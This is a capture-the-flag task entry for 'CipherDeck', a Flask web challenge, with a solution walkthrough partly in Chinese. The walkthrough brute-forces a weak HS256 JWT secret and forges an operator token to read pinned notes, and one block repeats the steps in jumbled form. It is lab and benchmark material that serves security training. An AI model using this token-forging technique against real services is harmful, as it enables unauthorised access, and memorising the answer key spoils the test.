# CTFARENA-086 — CipherDeck — Card Game Stats Vault
- Category: web
- Difficulty: medium
- Tags: owasp_2025_a04, cryptographic_failures, auth, weak_secret, python-flask
- Prior outcome: unknown

## Task
CipherDeck is the stats vault every player on the studio's
card-game platform uses to track their decks. The on-call operator
pins curated tournament notes that the team relies on. Recover the
operator's pinned tournament notes.


## Verified approach
1. 启动实例并等到 `ready`： ``` python -c "import _ctfy_instance as c; print(c.launch('CTFARENA-086', competition_id='<hex>'))" ``` 2. 用演示账号登录取得合法令牌： ``` POST /login Content-Type: application/x-www-form-urlencoded username=alice&password: <redacted> → {"ok": true, "token":"<redacted>"} ``` 3. 离线用候选字典爆破 HS256 密钥，命中 `deck2024`。 4. 自签 `{"sub":"operator","role":"operator"}` 后请求： ``` GET /me Authorization: Bearer <自签 jwt> ``` 5. 免费校验（不写提交记录）： ``` python -c "import _ctfy_instance as c; st,d=c.req('POST','/instances/<iid>/verify-answer',{'question_id':'flag','answer':'<CANDIDATE>'},timeout=40); print(st,d)" ``` 6. 确认 `correct=true` 后提交： ``` python -c "import _ctfy_instance as c; print(c.submit_flag('<iid>','<FLAG>',question_id='flag'))" ``` ```text CipherDeck is the stats vault every player on the studio's card-game platform uses to track their decks. The on-call operator pins curated tournament notes that the team relies on. Recover the operator's pinned tournament notes. {"ok":true,"pinned":"Tournament notes — FLAG{redacted}", "profile":{"role":"operator","username":"operator"}} python -c "import _ctfy_instance as c; print(c.launch('CTFARENA-086', competition_id='<hex>'))" POST /login Content-Type: application/x-www-form-urlencoded username=alice&password: <redacted> → {"ok": true, "token":"<redacted>"} GET /me Authorization: Bearer <自签 jwt> python -c "import _ctfy_instance as c; st,d=c.req('POST','/instances/<iid>/verify-answer',{'question_id':'flag','answer':'<CANDIDATE>'},timeout=40); print(st,d)" python -c "import _ctfy_instance as c; print(c.submit_flag('<iid>','<FLAG>',question_id='flag'))" ```

## Key requests
```text
POST /login
Content-Type: application/x-www-form-urlencoded
GET /me
Authorization: Bearer <自签 jwt>
```